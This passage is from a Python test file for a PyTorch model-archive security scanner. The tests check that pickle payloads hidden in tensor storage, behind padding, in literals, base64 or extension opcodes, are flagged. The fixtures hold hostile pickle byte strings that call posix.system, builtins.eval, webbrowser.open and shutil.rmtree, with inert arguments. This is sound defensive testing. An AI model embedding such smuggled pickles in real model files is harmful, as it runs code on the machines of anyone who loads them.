            b" ", pytorch_zip_scanner_module._PICKLE_DISCOVERY_SHORT_PROBE_BYTES, False, id="short-probe-control"
        ),
        pytest.param(
            b" ", pytorch_zip_scanner_module._TRUSTED_STORAGE_PICKLE_PROBE_BYTES + 8, True, id="past-trusted-probe"
        ),
        pytest.param(
            b"\0", pytorch_zip_scanner_module._TRUSTED_STORAGE_PICKLE_PROBE_BYTES + 8, True, id="nul-past-trusted-probe"
        ),
    ],
)
def test_pytorch_zip_discovery_padding_before_impossible_declared_prefix(
    tmp_path: Path, padding: bytes, offset: int, hidden_pickle: bool
) -> None:
    storage = padding * offset + _IMPOSSIBLE_BINUNICODE_PREFIX
    if hidden_pickle:
        storage += b"A" * 16 + _malicious_proto0_system_payload()
    storage = storage.ljust(pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES + 512, b"A")
    _assert_storage_probe(tmp_path, storage, incomplete=hidden_pickle)


def test_pytorch_zip_discovery_fails_closed_after_verified_nul_padding_separator(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_storage_nul_padding_separator_hidden_pickle.pt"
    storage_blob = b"\x00" * 70_000 + b"!cposix\nsystem\n)R."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b"!")

    _assert_incomplete_storage_discovery(result)


def test_pytorch_zip_discovery_skips_verified_nul_padding_with_benign_tensor_tail(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_storage_nul_padding_benign_tensor_tail.pt"
    storage_blob = b"\x00" * 70_000 + b"\x01\x02\x03\x04" * 16
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b"\x00")

    assert result.success is True
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert not any(
        check.name == "Pickle Discovery" and check.details.get("analysis_incomplete") for check in result.checks
    )


@pytest.mark.parametrize("prefix", [b"\x8a\xff", b"\x8b\xff\xff\xff\x7f"])
def test_pytorch_zip_discovery_fails_closed_for_impossible_long_prefix(
    tmp_path: Path,
    prefix: bytes,
) -> None:
    model_path = tmp_path / "referenced_storage_impossible_long_prefix_hidden_pickle.pt"
    storage_blob = prefix + _malicious_proto0_system_payload()
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b"!")

    _assert_incomplete_storage_discovery(result)


@pytest.mark.parametrize(
    "prefix", [b"T", b"X", b"B", b"U", b"C", b"\x8a", b"\x8b", b"\x8c", b"\x8d", b"\x8e", b"\x95", b"\x96"]
)
@pytest.mark.parametrize("has_global", [False, True])
def test_pytorch_zip_discovery_inspects_impossible_length_operand(
    tmp_path: Path, prefix: bytes, has_global: bool
) -> None:
    storage_blob = prefix + (b"c" if has_global else b"!") + b"os\nsystem\n."

    result = _scan_referenced_float_storage_blob(tmp_path, "overlapping_length_operand.pt", storage_blob)

    assert result.success is not has_global
    if has_global:
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
        assert any(
            check.name == "Pickle Discovery"
            and check.details.get("analysis_incomplete") is True
            and "archive/data/0" in check.details.get("zip_entries", [])
            for check in result.checks
        )
    else:
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]
        assert result.metadata.get("pickle_verdict") == "clean"


def test_pytorch_zip_discovery_treats_negative_long4_size_as_impossible() -> None:
    sample = b"\x8b\x00\x00\x00\x80" + _malicious_proto0_system_payload()

    assert (
        PyTorchZipScanner._impossible_declared_storage_prefix_header_end(
            sample,
            entry_size=(2**31) + len(_malicious_proto0_system_payload()),
        )
        == 5
    )


def test_pytorch_zip_discovery_treats_negative_binstring_size_as_impossible() -> None:
    sample = b"T\x00\x00\x00\x80" + _malicious_proto0_system_payload()
    binunicode_sample = b"X\x00\x00\x00\x80" + _malicious_proto0_system_payload()

    assert (
        PyTorchZipScanner._impossible_declared_storage_prefix_header_end(
            sample,
            entry_size=(2**31) + len(_malicious_proto0_system_payload()),
        )
        == 5
    )
    assert (
        PyTorchZipScanner._impossible_declared_storage_prefix_header_end(
            binunicode_sample,
            entry_size=(2**31) + len(_malicious_proto0_system_payload()),
        )
        is None
    )


_signal_and_control = pytest.mark.parametrize("has_signal", [True, False], ids=["signal", "same-size-control"])


def _assert_sized_storage_probe(
    tmp_path: Path, prefix: bytes, payload: bytes, has_signal: bool, *, pad_with: bytes = b"!"
) -> None:
    suffix = payload if has_signal else b"!" * len(payload)
    _assert_storage_probe(tmp_path, prefix + suffix, incomplete=has_signal, pad_with=pad_with)


@_signal_and_control
@pytest.mark.parametrize("padding_kib", [70, 118])
def test_pytorch_zip_discovery_binary_pickle_after_raw_candidate_budget_gap(
    tmp_path: Path, padding_kib: int, has_signal: bool
) -> None:
    payload = b"\x80\x04\x8c\x05posix\x94\x8c\x06system\x94\x93\x8c\x1decho inert-modelaudit-fixture\x94\x85R."
    _assert_sized_storage_probe(tmp_path, _candidate_gap_prefix(padding_size=padding_kib * 1024), payload, has_signal)


def _proto0_inst(argument: bytes, module: bytes = b"webbrowser") -> bytes:
    return b"(S'" + argument + b"'\ni" + module + b"\nopen\n."


@_signal_and_control
@pytest.mark.parametrize(
    "make_payload",
    [
        pytest.param(lambda: _proto0_inst(b"https://example.invalid/"), id="proto0-inst"),
        pytest.param(lambda: _proto0_inst(b"a" * (9 * 1024)), id="long-inst-operand"),
        pytest.param(lambda: _proto0_inst(b"a" * (70 * 1024)), id="cross-window-inst-operand"),
        pytest.param(lambda: _proto0_inst(b"https://example.invalid/", b"a" * (64 * 1024)), id="truncated-inst-module"),
        pytest.param(lambda: _pickle_binbytes(b"S" * (9 * 1024), tail=b"0Pexternal-storage-key\n."), id="persid"),
        pytest.param(lambda: b"Vposix\nVsystem\n\x93(Vtrue\ntR.", id="unicode-stack-global"),
        pytest.param(
            lambda: (
                _pickle_binunicode(b"posix")
                + _pickle_binunicode(b"system")
                + b"\x93"
                + _pickle_binunicode(b"true")
                + b"\x85R."
            ),
            id="headerless-binunicode-stack-global",
        ),
    ],
)
def test_pytorch_zip_discovery_operand_after_candidate_budget_gap(
    tmp_path: Path, make_payload: Callable[[], bytes], has_signal: bool
) -> None:
    _assert_sized_storage_probe(tmp_path, _candidate_gap_prefix(), make_payload(), has_signal)


@_signal_and_control
def test_pytorch_zip_discovery_proto0_inst_mark_before_budget_gap(tmp_path: Path, has_signal: bool) -> None:
    prefix = _candidate_gap_prefix(_IMPOSSIBLE_BINUNICODE_PREFIX + b"(", padding_size=0)
    payload = b"S'" + b"a" * (9 * 1024) + b"'\niwebbrowser\nopen\n."
    _assert_sized_storage_probe(tmp_path, prefix, payload, has_signal)


@_signal_and_control
def test_pytorch_zip_discovery_post_budget_long_unicode_stack_global(tmp_path: Path, has_signal: bool) -> None:
    payload = b"Vposix\nVsystem\n\x93(V" + b"a" * (9 * 1024) + b"\ntR."
    _assert_sized_storage_probe(
        tmp_path, _candidate_gap_prefix(_IMPOSSIBLE_BINUNICODE_PREFIX + b"!"), payload, has_signal, pad_with=b" "
    )


def test_pytorch_zip_discovery_fails_closed_for_proto0_inst_operand_crossing_candidate_cap(tmp_path: Path) -> None:
    _assert_storage_probe(tmp_path, _candidate_gap_prefix() + _proto0_inst(b"a" * 8_180), incomplete=True)


def test_pytorch_zip_discovery_fails_closed_for_long_persid_operand_after_budget_gap(tmp_path: Path) -> None:
    payload = b"P" + b"A" * (9 * 1024) + b"\n."
    _assert_storage_probe(tmp_path, _candidate_gap_prefix() + payload, incomplete=True)


def test_pytorch_zip_discovery_skips_marker_rich_binbytes_persid_near_match(tmp_path: Path) -> None:
    payload = _pickle_binbytes(b"Q!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1))
    _assert_storage_probe(tmp_path, _candidate_gap_prefix(padding_size=0) + payload, incomplete=False)


@pytest.mark.parametrize(
    "make_literal",
    [
        pytest.param(lambda pad: _pickle_binbytes(b"P" + pad), id="binbytes-leading-p"),
        pytest.param(lambda pad: _pickle_binbytes(pad + b"P" + pad), id="binbytes-deep-p"),
        pytest.param(lambda pad: _pickle_binunicode(pad + b"P" + pad) + b".", id="binunicode-deep-p"),
        pytest.param(lambda pad: _pickle_binunicode8(pad + b"P" + pad) + b".", id="binunicode8-deep-p"),
        pytest.param(lambda pad: _pickle_binbytes(b"(" + pad + b"ishutil\nrmtree\n" + pad), id="binbytes-inst"),
    ],
)
def test_pytorch_zip_discovery_skips_markers_inside_literal_after_budget_gap(
    tmp_path: Path, make_literal: Callable[[bytes], bytes]
) -> None:
    literal = make_literal(b"!" * (9 * 1024))
    _assert_storage_probe(tmp_path, _candidate_gap_prefix() + literal, incomplete=False)


def test_pytorch_zip_discovery_skips_p_marker_beyond_literal_lookback(tmp_path: Path) -> None:
    padding = b"!" * (pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES * 4 + 32)
    literal = _pickle_binbytes(padding + b"P" + b"!" * (9 * 1024))
    _assert_storage_probe(tmp_path, _candidate_gap_prefix() + literal, incomplete=False)


def test_pytorch_zip_discovery_skips_literal_p_marker_after_decoy_headers(tmp_path: Path) -> None:
    decoy_headers = b"B!!!!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    literal = _pickle_binbytes(decoy_headers + b"P" + b"!" * (9 * 1024))
    _assert_storage_probe(tmp_path, _candidate_gap_prefix() + literal, incomplete=False)


def test_pytorch_zip_discovery_fails_closed_for_overlapping_persid_literal_decoy(tmp_path: Path) -> None:
    _assert_storage_probe(tmp_path, _candidate_gap_prefix() + b"B\x06\x00\x00\x00!!!!Px\n.", incomplete=True)


def test_pytorch_zip_discovery_fails_closed_for_overlapping_persid_text_literal_decoy(tmp_path: Path) -> None:
    padding = b"!" * (9 * 1024)
    literal = _pickle_binunicode(padding + b"Pexternal-storage-key\n." + padding) + b"."
    _assert_storage_probe(tmp_path, _candidate_gap_prefix() + literal, incomplete=True)


@_signal_and_control
def test_pytorch_zip_discovery_overlapping_persid_after_many_literal_markers(tmp_path: Path, has_signal: bool) -> None:
    markers = b"Q!" * pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES
    terminator = b"\n" if has_signal else b"!"
    literal = _pickle_binunicode(markers + b"Pexternal-storage-key" + terminator + b".!") + b"."
    _assert_storage_probe(tmp_path, _candidate_gap_prefix() + literal, incomplete=has_signal)


@pytest.mark.parametrize("marker_noise", [b"S!", b"S'!", b'S"!'])
def test_pytorch_zip_discovery_skips_invalid_proto0_string_marker_budget_noise(
    tmp_path: Path, marker_noise: bytes
) -> None:
    _assert_storage_probe(tmp_path, _candidate_gap_prefix() + marker_noise * 128, incomplete=False)


def test_pytorch_zip_discovery_skips_referenced_float_storage_extension_like_bytes(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_float_storage_extension_like_bytes.pt"
    storage_blob = b"\x8c\x01\xff\x3f\x82\x01\xff\x3f"
    result = _scan_referenced_float_storage(model_path, storage_blob)

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)
    assert not any(check.details.get("pickle_filename") == "archive/data/0" for check in result.checks)


def test_pytorch_zip_discovery_skips_referenced_yolov5n6_storage_prefix(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_yolov5n6_storage_prefix.pt"
    storage_blob = _yolov5n6_tensor_storage_prefix_bytes()
    result = _scan_referenced_float_storage(model_path, storage_blob)

    _assert_clean_metadata_pickle_only(result)
    assert any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)
    assert not any(check.details.get("pickle_filename") == "archive/data/0" for check in result.checks)


def test_pytorch_zip_discovery_scans_trailing_pickle_after_yolov5n6_scalar_prefix(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_yolov5n6_prefix_trailing_pickle.pt"
    storage_blob = _yolov5n6_tensor_storage_prefix_bytes()[:4] + _malicious_proto0_system_payload()
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_binary_pickle_after_trivial_scalar_prefix(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_trailing_binary_pickle.pt"
    storage_blob = b"N." + _malicious_eval_pickle_payload()
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_binary_pickle_opcode_crossing_trusted_probe_boundary(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_binary_opcode_boundary.pt"
    storage_blob = _storage_at_trusted_probe(_malicious_eval_pickle_payload(), 1)
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_binary_pickle_after_mixed_padding_trivial_prefix(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_mixed_padding_binary_pickle.pt"
    storage_blob = b"N." + (b"\xff\xfe" * 3000) + _malicious_eval_pickle_payload()
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b"\x00")

    assert result.success is False
    assert result.metadata.get("pickle_verdict") == "malicious"
    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


@pytest.mark.parametrize(
    ("opcode", "bytes_in_probe"),
    [
        pytest.param(_pickle_short_binunicode(b"abc"), 1, id="short-binunicode"),
        pytest.param(b"J\x01\x00\x00\x00", 1, id="binint"),
        pytest.param(b"I1\n.", 2, id="protocol0-int"),
        pytest.param(_pickle_binunicode(b"abc"), 1, id="binunicode-length"),
        pytest.param(_pickle_frame(b"\x85"), 10, id="frame-without-stop"),
        pytest.param(b"#", 1, id="comment-marker"),
    ],
)
def test_pytorch_zip_discovery_scans_after_opcode_at_trusted_probe_boundary(
    tmp_path: Path, opcode: bytes, bytes_in_probe: int
) -> None:
    storage = _storage_at_trusted_probe(opcode, bytes_in_probe) + _malicious_proto0_system_payload()
    _assert_referenced_storage_critical(tmp_path / "storage.pt", storage)


def test_pytorch_zip_discovery_scans_binbytes_literal_after_trivial_stream(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_binbytes_literal_after_trivial_stream.pt"
    encoded_payload = base64.b64encode(_malicious_proto0_system_payload())
    storage_blob = b"N." + _pickle_binbytes(encoded_payload)
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_malformed_separator_run_in_expanded_probe(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_malformed_separator_run_expanded.pt"
    encoded_payload = base64.b64encode(_malicious_proto0_system_payload())
    storage_blob = b"N." + (b"!" * 5000) + _proto0_string_literal(encoded_payload)
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_literal_route_bounds_long_base64_without_size_only_signal(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    decode_lengths: list[int] = []

    def bounded_decode(token: bytes, *, validate: bool) -> bytes:
        assert validate is True
        decode_lengths.append(len(token))
        assert len(token) <= _storage_literals._BASE64_WINDOW_BYTES
        return b"ordinary metadata"

    monkeypatch.setattr(base64, "b64decode", bounded_decode)
    token = b"A" * (_storage_literals._BASE64_WINDOW_BYTES + 1024)

    assert pytorch_zip_scanner_module._LITERAL_MATCHER.matches(token) is False
    assert decode_lengths
    assert max(decode_lengths) <= _storage_literals._BASE64_WINDOW_BYTES


def test_pytorch_zip_discovery_scans_extension_opcode_crossing_trusted_probe_boundary(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_ext_opcode_boundary.pt"
    storage_blob = _storage_at_trusted_probe(b"\x82\x01.", 1)
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        check.details.get("pickle_rule_code") == "EXTENSION_REF"
        and check.details.get("pickle_filename") == "archive/data/0"
        for check in result.checks
    ) or any(
        issue.details.get("pickle_rule_code") == "EXTENSION_REF"
        and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_routes_encoded_extension_with_truncated_operand(tmp_path: Path) -> None:
    _assert_truncated_encoded_extension(
        tmp_path, ("referenced_truncated_extension_operand.pt"), (b"S'ggFxAIwFeA=='\n.")
    )


def test_pytorch_zip_discovery_routes_encoded_extension_with_live_mark_context(tmp_path: Path) -> None:
    _assert_truncated_encoded_extension(tmp_path, ("referenced_live_mark_extension.pt"), (b"S'KE4wggEpb/8='\n."))


def test_pytorch_zip_discovery_routes_encoded_extension_operand_cut_after_recovered_mark(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_recovered_mark_extension_boundary.pt"
    nested_payload = (
        b"(" + (b"N" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES - 2)) + b"\x82\x01)R."
    )
    storage_blob = _proto0_string_literal(base64.b64encode(nested_payload))
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert "archive/data/0" in result.metadata["pickle_files"]


def test_pytorch_zip_discovery_routes_nested_mark_extension_context(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_nested_mark_extension.pt"
    payload = b"(N(N10\x82\x01)o\xff"
    storage_blob = b"C" + bytes([len(payload)]) + payload + b"."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert "archive/data/0" in result.metadata["pickle_files"]


def test_pytorch_zip_discovery_routes_exact_fit_binbytes_storage_without_stop(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_exact_fit_binbytes_without_stop.pt"
    byte_literal = (b"A" * 5002) + b"cposix\nsystem\n)R."
    storage_blob = b"B" + len(byte_literal).to_bytes(4, "little") + byte_literal
    assert len(storage_blob) == 5024

    result = _scan_referenced_float_storage(model_path, storage_blob)

    assert result.success is False
    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


@pytest.mark.parametrize(
    "payload",
    [
        b"\x82\x01q\x00\xff",
        (b"N." * 70) + b"(\x82\x01)R\xff",
    ],
)
def test_pytorch_zip_discovery_routes_encoded_extension_fail_closed_suffixes(
    tmp_path: Path,
    payload: bytes,
) -> None:
    model_path = tmp_path / "referenced_extension_fail_closed_suffix.pt"
    storage_blob = b"S'" + base64.b64encode(payload) + b"'\n."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert "archive/data/0" in result.metadata["pickle_files"]


@pytest.mark.parametrize(
    "payload",
    [
        b"(" * 20 + b"\xff" + (b"\x82\x01\xff" * 4) + b"\x82\x01)R.",
        (b"(" * 10) + b"\xff" + (b"\x82\x01\xff" * 10) + b"cposix\nsystem\n)R.",
        (b"(\xff" * pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES) + b"(](NNNe0\x82\x01)o",
    ],
)
def test_pytorch_zip_preserves_later_payload_after_exhausted_extension_context(
    tmp_path: Path,
    payload: bytes,
) -> None:
    model_path = tmp_path / "referenced_extension_exhausted_context_later_payload.pt"
    storage_blob = b"C" + bytes([len(payload)]) + payload + b"."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


@pytest.mark.parametrize("prefix", [b"N.N.", b"N.I1\n."], ids=["none-none", "none-int"])
def test_pytorch_zip_discovery_scans_repeated_trivial_prefix_crossing_trusted_probe_boundary(
    tmp_path: Path, prefix: bytes
) -> None:
    storage = _storage_at_trusted_probe(_malicious_proto0_system_payload(), 5, prefix=prefix)
    _assert_referenced_storage_critical(tmp_path / "storage.pt", storage)


def test_pytorch_zip_discovery_skips_padding_only_expanded_probe(
    tmp_path: Path,
) -> None:
    _assert_storage_padding_clean(tmp_path, ("referenced_scalar_prefix_padding_only_expanded.pt"), (b"\x00"), (70_002))


@pytest.mark.parametrize("hidden_pickle", [False, True])
def test_pytorch_zip_discovery_spends_literal_budget_on_distinct_windows(tmp_path: Path, hidden_pickle: bool) -> None:
    storage = (b"N.!" + b"S'p'\n0" * 6 + b"N.").ljust(5000, b"!")
    if hidden_pickle:
        storage += _malicious_proto0_system_payload()
    result = _scan_referenced_float_storage_blob(tmp_path, "expanded-storage.pt", storage)

    if hidden_pickle:
        assert "archive/data/0" in result.metadata["pickle_files"]
        assert any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)
    else:
        _assert_storage_probe_skipped_cleanly(result)


def test_pytorch_zip_discovery_checks_long_window_before_padding_budget(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_long_window_before_padding_budget.pt"
    malicious_suffix = _malicious_proto0_system_payload()
    storage_blob = b"N." + (b" " * (pytorch_zip_scanner_module._TRUSTED_STORAGE_PICKLE_PROBE_BYTES - len(b"N.")))
    storage_blob += malicious_suffix
    storage_blob += b"\x00" * (pytorch_zip_scanner_module._PICKLE_DISCOVERY_PADDING_PROBE_BYTES + 4 - len(storage_blob))
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/data/0", storage_blob)

    scanner = PyTorchZipScanner()
    budget = [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]
    result = ScanResult(scanner_name="pytorch_zip")
    with zipfile.ZipFile(model_path) as zip_file:
        entry = zip_file.getinfo("archive/data/0")
        looks_like_pickle = scanner._trusted_storage_entry_looks_like_pickle(
            zip_file,
            entry,
            result,
            max_probe_bytes=pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES,
            padding_probe_bytes_remaining=budget,
        )

    assert looks_like_pickle is True
    assert budget == [0]


def test_pytorch_zip_discovery_charges_whitespace_probe_before_expanded_read(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = tmp_path / "referenced_whitespace_padding_budget_before_read.pt"
    storage_blob = b" " * (pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES + 1)
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/data/0", storage_blob)

    scanner = PyTorchZipScanner()
    original_read_member_prefix = scanner._read_member_prefix
    read_sizes: list[int] = []

    def recording_read_member_prefix(
        zip_file: zipfile.ZipFile,
        entry: zipfile.ZipInfo,
        max_bytes: int,
        *,
        phase: str,
        result: ScanResult,
    ) -> bytes:
        read_sizes.append(max_bytes)
        return original_read_member_prefix(zip_file, entry, max_bytes, phase=phase, result=result)

    monkeypatch.setattr(scanner, "_read_member_prefix", recording_read_member_prefix)
    result = ScanResult(scanner_name="pytorch_zip")
    with zipfile.ZipFile(model_path) as zip_file:
        entry = zip_file.getinfo("archive/data/0")
        with pytest.raises(ValueError, match="trusted PyTorch storage padding probe budget exceeded"):
            scanner._trusted_storage_entry_looks_like_pickle(
                zip_file,
                entry,
                result,
                max_probe_bytes=pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES,
                padding_probe_bytes_remaining=[1],
            )

    assert max(read_sizes) <= pytorch_zip_scanner_module._TRUSTED_STORAGE_PICKLE_PROBE_BYTES


def test_pytorch_zip_discovery_fails_closed_for_unread_headerless_padding(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_headerless_padding_budget_gap.pt"
    storage_blob = b"C\x01x." + (b" " * (pytorch_zip_scanner_module._PICKLE_DISCOVERY_PADDING_PROBE_BYTES + 1))
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/data/0", storage_blob)

    scanner = PyTorchZipScanner()
    result = ScanResult(scanner_name="pytorch_zip")
    with zipfile.ZipFile(model_path) as zip_file:
        entry = zip_file.getinfo("archive/data/0")
        with pytest.raises(ValueError, match="trusted PyTorch storage padding probe limit reached"):
            scanner._trusted_storage_entry_looks_like_pickle(
                zip_file,
                entry,
                result,
                max_probe_bytes=pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES,
                padding_probe_bytes_remaining=[2 * pytorch_zip_scanner_module._PICKLE_DISCOVERY_PADDING_PROBE_BYTES],
            )


@pytest.mark.parametrize(
    "executable_candidate",
    [
        base64.b64decode("ggEpUg=="),
        base64.b64decode("ggFOMClS"),
        base64.b64decode("ggEoTjEpUg=="),
        b"\x82\x01q\x00N\x9400h\x00)R",
        b"\x82\x01q\x00](NNNe0)R",
        b"(\x82\x01)o",
        b"(N0\x82\x01o",
        b"\x82\x01Na",
        b"\x82\x01NNs",
        b"\x82\x01(Ne",
        b"\x82\x01(NNu",
        b"\x82\x01(N\x90",
        b"\x82\x01",
        b"(C\x02(.0\x82\x01o",
    ],
)
def test_pytorch_zip_routes_raw_nested_extension_reduce_candidate_without_stop(executable_candidate: bytes) -> None:
    assert PyTorchZipScanner._raw_nested_extension_opcode_candidate_has_structural_signal(
        executable_candidate,
        [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
    )


@pytest.mark.parametrize(
    "benign_candidate",
    [
        b"(C\x02\x82\x01o",
    ],
)
def test_pytorch_zip_skips_raw_nested_extension_reduce_candidate_removed_or_shadowed(
    benign_candidate: bytes,
) -> None:
    assert not PyTorchZipScanner._raw_nested_extension_opcode_candidate_has_structural_signal(
        benign_candidate,
        [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
    )


def test_pytorch_zip_routes_unknown_extension_opcode_when_fail_closed_requested() -> None:
    assert PyTorchZipScanner._raw_nested_extension_opcode_candidate_has_structural_signal(
        b"\x82\x01\xff",
        [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
        fail_closed_on_unknown_after_extension=True,
    )
    assert not PyTorchZipScanner._raw_nested_extension_opcode_candidate_has_structural_signal(
        b"\x82\x01\xff",
        [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
    )


def test_pytorch_zip_raw_nested_extension_boundary_recovery_charges_shared_budget() -> None:
    malformed_candidate = b"(" * 256 + b"\xff\x82\x01."
    parse_budget_remaining = [3]

    assert PyTorchZipScanner._raw_nested_extension_opcode_candidate_has_structural_signal(
        malformed_candidate,
        parse_budget_remaining,
    )
    assert parse_budget_remaining == [0]


def test_pytorch_zip_raw_nested_extension_routes_live_mark_after_context_budget_exhaustion() -> None:
    value = (b"(\xff" * pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES) + b"(](NNNe0\x82\x01)o"

    assert PyTorchZipScanner._raw_nested_extension_opcode_candidate_has_structural_signal(
        value,
        [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
    )
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value)


def test_pytorch_zip_raw_nested_extension_routes_recovered_operand_boundary() -> None:
    value = b"(" + (b"N" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES - 2)) + b"\x82\x01)R."

    assert PyTorchZipScanner._raw_nested_extension_opcode_candidate_has_structural_signal(
        value,
        [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
    )
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value)


def test_pytorch_zip_raw_nested_extension_skips_incomplete_opcode_after_budget_noise() -> None:
    value = (b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)) + b"A" * 10 + b"\x82"

    assert not PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value)


def test_pytorch_zip_raw_nested_extension_routes_later_pickle_after_budget_noise() -> None:
    nested_pickle = b"\x80\x04\x8c\x08builtins\x8c\x04eval\x93\x8c\x031+1\x85R."
    value = (
        (b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1))
        + b"A" * 10
        + b"\x82\x01"
        + (b" " * pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES)
        + nested_pickle
    )

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value)


def test_pytorch_zip_raw_nested_extension_budget_exhaustion_routes_without_fallback(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value = (
        (b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1))
        + (b"(" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 6))
        + b"\xff"
        + (b"\x82\x01" * 1900)
    )

    def fail_if_called(_candidate: bytes) -> bool:
        raise AssertionError("fallback parser should not run after extension context budget exhaustion")

    monkeypatch.setattr(
        PyTorchZipScanner,
        "_extension_candidate_after_exhausted_context_should_scan",
        staticmethod(fail_if_called),
    )
    parse_budget_remaining = [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES]

    assert PyTorchZipScanner._raw_nested_extension_opcode_candidate_has_structural_signal(
        value,
        parse_budget_remaining,
    )
    assert parse_budget_remaining == [0]


def test_pytorch_zip_raw_nested_extension_routes_headerless_literal_extension_tail() -> None:
    assert PyTorchZipScanner._raw_nested_extension_opcode_candidate_has_structural_signal(
        b"C\x01x0\x82\x01",
        [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
    )


def test_pytorch_zip_raw_nested_extension_scan_shares_candidate_budget(monkeypatch: pytest.MonkeyPatch) -> None:
    remaining_budget_seen: list[int] = []

    def no_signal(
        _candidate: bytes,
        parse_budget_remaining: list[int],
        *,
        fail_closed_on_unknown_after_extension: bool = False,
        nested_literal_depth: int = 0,
        search_end: int | None = None,
